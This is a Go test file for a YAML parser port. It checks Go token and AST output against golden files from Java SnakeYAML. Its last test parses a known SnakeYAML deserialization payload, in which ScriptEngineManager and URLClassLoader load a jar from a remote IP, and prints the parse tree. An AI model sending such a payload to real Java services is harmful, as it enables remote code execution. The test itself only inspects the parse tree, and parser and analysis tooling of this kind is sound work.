package tests

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/weaweawe01/snakeyaml-ast"
	"github.com/weaweawe01/snakeyaml-ast/internal/composer"
	"github.com/weaweawe01/snakeyaml-ast/internal/node"
	"github.com/weaweawe01/snakeyaml-ast/internal/parser"
	"github.com/weaweawe01/snakeyaml-ast/internal/reader"
	"github.com/weaweawe01/snakeyaml-ast/internal/resolver"
	"github.com/weaweawe01/snakeyaml-ast/internal/scanner"
	"github.com/weaweawe01/snakeyaml-ast/internal/token"
)

// snakeyamlRoot returns the snakeyaml-master root directory.
// tests/ is inside go_snakeyaml/ which is inside snakeyaml-master/
func snakeyamlRoot() string {
	wd, _ := os.Getwd()
	return filepath.Dir(filepath.Dir(wd))
}

// goldenDir returns the path to the golden test data directory.
func goldenDir() string {
	wd, _ := os.Getwd()
	return filepath.Join(filepath.Dir(wd), "testdata", "golden")
}

// goldenPath constructs the golden file path for a given yaml file and extension (e.g. ".token" or ".ast").
// yamlFile is a full path under src/test/resources/, e.g. .../specification/example2_1.yaml
// Returns the corresponding golden file path, e.g. .../testdata/golden/specification/example2_1.token
func goldenPath(yamlFile, ext string) string {
	root := snakeyamlRoot()
	resDir := filepath.Join(root, "src", "test", "resources")
	rel, _ := filepath.Rel(resDir, yamlFile)
	base := strings.TrimSuffix(rel, ".yaml")
	return filepath.Join(goldenDir(), base+ext)
}

// readGolden reads a golden file. Returns content, or error if missing or if .err marker exists.
func readGolden(yamlFile, ext string) (string, error) {
	errPath := goldenPath(yamlFile, ext+".err")
	if _, err := os.Stat(errPath); err == nil {
		return "", fmt.Errorf("java oracle error marker: %s", errPath)
	}
	gPath := goldenPath(yamlFile, ext)
	data, err := os.ReadFile(gPath)
	if err != nil {
		return "", fmt.Errorf("golden file missing: %s", gPath)
	}
	return string(data), nil
}

// --- Token formatting (must match Java OracleCli output) ---

func fmtTokenID(id token.ID) string {
	switch id {
	case token.StreamStartID:
		return "<stream start>"
	case token.StreamEndID:
		return "<stream end>"
	case token.DirectiveID:
		return "<directive>"
	case token.DocumentStartID:
		return "<document start>"
	case token.DocumentEndID:
		return "<document end>"
	case token.BlockSequenceStartID:
		return "<block sequence start>"
	case token.BlockMappingStartID:
		return "<block mapping start>"
	case token.BlockEndID:
		return "<block end>"
	case token.FlowSequenceStartID:
		return "["
	case token.FlowSequenceEndID:
		return "]"
	case token.FlowMappingStartID:
		return "{"
	case token.FlowMappingEndID:
		return "}"
	case token.FlowEntryID:
		return ","
	case token.BlockEntryID:
		return "-"
	case token.KeyID:
		return "?"
	case token.ValueID:
		return ":"
	case token.AliasID:
		return "<alias>"
	case token.AnchorID:
		return "<anchor>"
	case token.TagID:
		return "<tag>"
	case token.ScalarID:
		return "<scalar>"
	case token.CommentID:
		return "#"
	}
	return "Unknown"
}

func fmtTokenClass(id token.ID) string {
	switch id {
	case token.StreamStartID:
		return "StreamStartToken"
	case token.StreamEndID:
		return "StreamEndToken"
	case token.DirectiveID:
		return "DirectiveToken"
	case token.DocumentStartID:
		return "DocumentStartToken"
	case token.DocumentEndID:
		return "DocumentEndToken"
	case token.BlockSequenceStartID:
		return "BlockSequenceStartToken"
	case token.BlockMappingStartID:
		return "BlockMappingStartToken"
	case token.BlockEndID:
		return "BlockEndToken"
	case token.FlowSequenceStartID:
		return "FlowSequenceStartToken"
	case token.FlowSequenceEndID:
		return "FlowSequenceEndToken"
	case token.FlowMappingStartID:
		return "FlowMappingStartToken"
	case token.FlowMappingEndID:
		return "FlowMappingEndToken"
	case token.FlowEntryID:
		return "FlowEntryToken"
	case token.BlockEntryID:
		return "BlockEntryToken"
	case token.KeyID:
		return "KeyToken"
	case token.ValueID:
		return "ValueToken"
	case token.AliasID:
		return "AliasToken"
	case token.AnchorID:
		return "AnchorToken"
	case token.TagID:
		return "TagToken"
	case token.ScalarID:
		return "ScalarToken"
	case token.CommentID:
		return "CommentToken"
	}
	return "UnknownToken"
}

func fmtToken(index int, tok *token.Token) string {
	startLine := tok.StartMark.Line + 1
	startCol := tok.StartMark.Column + 1
	endLine := tok.EndMark.Line + 1
	endCol := tok.EndMark.Column + 1

	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("[%02d] %-16s", index, fmtTokenID(tok.ID)))
	sb.WriteString(" ")
	sb.WriteString(fmtTokenClass(tok.ID))
	sb.WriteString(fmt.Sprintf(" @ %d:%d -> %d:%d", startLine, startCol, endLine, endCol))

	if tok.ID == token.ScalarID {
		sb.WriteString(" value=")
		sb.WriteString(tok.Value)
	} else if tok.ID == token.TagID {
		handle := tok.Tag.Handle
		if handle == "" {
			handle = "null"
		}
		sb.WriteString(" handle=")
		sb.WriteString(handle)
		sb.WriteString(" suffix=")
		sb.WriteString(tok.Tag.Suffix)
	} else if tok.ID == token.AnchorID {
		sb.WriteString(" value=")
		sb.WriteString(tok.Value)
	}
	return sb.String()
}

// --- Go pipeline helpers ---

func goTokenDump(yaml string) string {
	r := reader.NewStreamReader(yaml)
	sc := scanner.NewScanner(r)

	var sb strings.Builder
	index := 0
	for sc.CheckToken() {
		tok := sc.GetToken()
		sb.WriteString(fmtToken(index, tok))
		sb.WriteString("\n")
		if tok.ID == token.StreamEndID {
			break
		}
		index++
	}
	return sb.String()
}

func goASTDump(yaml string) string {
	r := reader.NewStreamReader(yaml)
	sc := scanner.NewScanner(r)
	p := parser.NewParser(sc)
	res := resolver.NewResolver()
	comp := composer.NewComposer(p, res)

	var lines []string
	for comp.CheckNode() {
		root := comp.GetNode()
		dumpNode(root, "root", &lines)
	}
	return strings.Join(lines, "\n") + "\n"
}

func dumpNode(n *node.Node, path string, lines *[]string) {
	nid := "unknown"
	switch n.NodeID {
	case node.ScalarNodeID:
		nid = "scalar"
	case node.SequenceNodeID:
		nid = "sequence"
	case node.MappingNodeID:
		nid = "mapping"
	}
	*lines = append(*lines, fmt.Sprintf("%s => %s tag=%s", path, nid, n.Tag))

	switch n.NodeID {
	case node.ScalarNodeID:
		*lines = append(*lines, fmt.Sprintf("%s.value=%s", path, n.Value))
	case node.SequenceNodeID:
		for i, child := range n.Values {
			dumpNode(child, fmt.Sprintf("%s[%d]", path, i), lines)
		}
	case node.MappingNodeID:
		for i, tuple := range n.Tuples {
			base := fmt.Sprintf("%s{%d}", path, i)
			dumpNode(tuple.KeyNode, base+".key", lines)
			dumpNode(tuple.ValueNode, base+".value", lines)
		}
	}
}

// --- Comparison helpers ---

func normalizeLines(s string) []string {
	s = strings.ReplaceAll(strings.TrimRight(s, "\r\n"), "\r\n", "\n")
	return strings.Split(s, "\n")
}

func diffLines(t *testing.T, label string, got, want string) {
	t.Helper()
	gotLines := normalizeLines(got)
	wantLines := normalizeLines(want)

	maxLen := len(gotLines)
	if len(wantLines) > maxLen {
		maxLen = len(wantLines)
	}

	for i := 0; i < maxLen; i++ {
		var g, w string
		if i < len(gotLines) {
			g = gotLines[i]
		}
		if i < len(wantLines) {
			w = wantLines[i]
		}
		if g != w {
			t.Errorf("[%s] line %d mismatch:\n  Go:   %q\n  Java: %q", label, i+1, g, w)
			return
		}
	}
}

// yamlTestFiles returns YAML files from multiple test resource directories
func yamlTestFiles(dirs ...string) []string {
	root := snakeyamlRoot()
	var files []string
	for _, dir := range dirs {
		full := filepath.Join(root, "src", "test", "resources", dir)
		entries, err := os.ReadDir(full)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() && strings.HasSuffix(e.Name(), ".yaml") {
				files = append(files, filepath.Join(full, e.Name()))
			}
		}
	}
	return files
}

func specFiles() []string {
	return yamlTestFiles("specification")
}

func TestTokenRegression(t *testing.T) {
	files := specFiles()
	if len(files) == 0 {
		t.Skip("no spec yaml files found")
	}

	for _, f := range files {
		name := filepath.Base(f)
		t.Run(name, func(t *testing.T) {
			content, err := os.ReadFile(f)
			if err != nil {
				t.Fatalf("read file: %v", err)
			}

			javaOut, err := readGolden(f, ".token")
			if err != nil {
				t.Skipf("golden file error: %v", err)
			}

			goOut := goTokenDump(string(content))
			diffLines(t, "token/"+name, goOut, javaOut)
		})
	}
}

func TestASTRegression(t *testing.T) {
	files := specFiles()
	if len(files) == 0 {
		t.Skip("no spec yaml files found")
	}

	for _, f := range files {
		name := filepath.Base(f)
		t.Run(name, func(t *testing.T) {
			content, err := os.ReadFile(f)
			if err != nil {
				t.Fatalf("read file: %v", err)
			}

			javaOut, err := readGolden(f, ".ast")
			if err != nil {
				t.Skipf("golden file error: %v", err)
			}

			goOut := goASTDump(string(content))
			diffLines(t, "ast/"+name, goOut, javaOut)
		})
	}
}

func TestTokenRegressionExtended(t *testing.T) {
	dirs := []string{"constructor", "examples", "pyyaml", "recursive"}
	files := yamlTestFiles(dirs...)
	if len(files) == 0 {
		t.Skip("no yaml files found")
	}

	for _, f := range files {
		dir := filepath.Base(filepath.Dir(f))
		name := dir + "/" + filepath.Base(f)
		t.Run(name, func(t *testing.T) {
			content, err := os.ReadFile(f)
			if err != nil {
				t.Fatalf("read file: %v", err)
			}

			javaOut, err := readGolden(f, ".token")
			if err != nil {
				t.Skipf("golden file error: %v", err)
			}

			goOut, goErr := safeGoTokenDump(string(content))
			if goErr != nil {
				t.Fatalf("Go scanner error: %v", goErr)
			}

			diffLines(t, "token/"+name, goOut, javaOut)
		})
	}
}

func TestASTRegressionExtended(t *testing.T) {
	dirs := []string{"constructor", "examples", "pyyaml", "recursive"}
	files := yamlTestFiles(dirs...)
	if len(files) == 0 {
		t.Skip("no yaml files found")
	}

	for _, f := range files {
		dir := filepath.Base(filepath.Dir(f))
		name := dir + "/" + filepath.Base(f)
		t.Run(name, func(t *testing.T) {
			content, err := os.ReadFile(f)
			if err != nil {
				t.Fatalf("read file: %v", err)
			}

			javaOut, err := readGolden(f, ".ast")
			if err != nil {
				t.Skipf("golden file error: %v", err)
			}

			goOut, goErr := safeGoASTDump(string(content))
			if goErr != nil {
				t.Fatalf("Go AST error: %v", goErr)
			}

			diffLines(t, "ast/"+name, goOut, javaOut)
		})
	}
}

// safeGoTokenDump wraps goTokenDump with panic recovery
func safeGoTokenDump(yaml string) (result string, err error) {
	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("panic: %v", r)
		}
	}()
	return goTokenDump(yaml), nil
}

// safeGoASTDump wraps goASTDump with panic recovery
func safeGoASTDump(yaml string) (result string, err error) {
	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("panic: %v", r)
		}
	}()
	return goASTDump(yaml), nil
}

// TestTokenRegressionAll tests token output for ALL available golden directories.
func TestTokenRegressionAll(t *testing.T) {
	allDirs := []string{
		"compactnotation", "constructor", "env", "examples",
		"immutable", "issues", "javabeans", "pyyaml",
		"reader", "recursive", "representer", "ruby", "template",
	}
	files := yamlTestFiles(allDirs...)
	if len(files) == 0 {
		t.Skip("no yaml files found")
	}

	for _, f := range files {
		dir := filepath.Base(filepath.Dir(f))
		name := dir + "/" + filepath.Base(f)
		t.Run(name, func(t *testing.T) {
			content, err := os.ReadFile(f)
			if err != nil {
				t.Fatalf("read file: %v", err)
			}

			javaOut, err := readGolden(f, ".token")
			if err != nil {
				t.Skipf("golden file error: %v", err)
			}

			goOut, goErr := safeGoTokenDump(string(content))
			if goErr != nil {
				t.Fatalf("Go scanner error: %v", goErr)
			}

			diffLines(t, "token/"+name, goOut, javaOut)
		})
	}
}

// TestASTRegressionAll tests AST output for ALL available golden directories.
func TestASTRegressionAll(t *testing.T) {
	allDirs := []string{
		"compactnotation", "constructor", "env", "examples",
		"immutable", "issues", "javabeans", "pyyaml",
		"reader", "recursive", "representer", "ruby", "template",
	}
	files := yamlTestFiles(allDirs...)
	if len(files) == 0 {
		t.Skip("no yaml files found")
	}

	for _, f := range files {
		dir := filepath.Base(filepath.Dir(f))
		name := dir + "/" + filepath.Base(f)
		t.Run(name, func(t *testing.T) {
			content, err := os.ReadFile(f)
			if err != nil {
				t.Fatalf("read file: %v", err)
			}

			javaOut, err := readGolden(f, ".ast")
			if err != nil {
				t.Skipf("golden file error: %v", err)
			}

			goOut, goErr := safeGoASTDump(string(content))
			if goErr != nil {
				t.Fatalf("Go AST error: %v", goErr)
			}

			diffLines(t, "ast/"+name, goOut, javaOut)
		})
	}
}

func TestASTPrint(t *testing.T) {
	str := `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://192.168.91.129:5555/yaml-payload/yaml-payload.jar"]]]]`

	root, err := snakeyaml.Parse(str)
	if err != nil {
		fmt.Println("parse error:", err)
		return
	}

	snakeyaml.Walk(root, func(path string, n *snakeyaml.Node) {
		switch n.Kind {
		case snakeyaml.ScalarNode:
			fmt.Printf("%s => %s tag=%s value=%q\n", path, n.Kind, n.Tag, n.Value)
		default:
			fmt.Printf("%s => %s tag=%s\n", path, n.Kind, n.Tag)
		}
	})
}
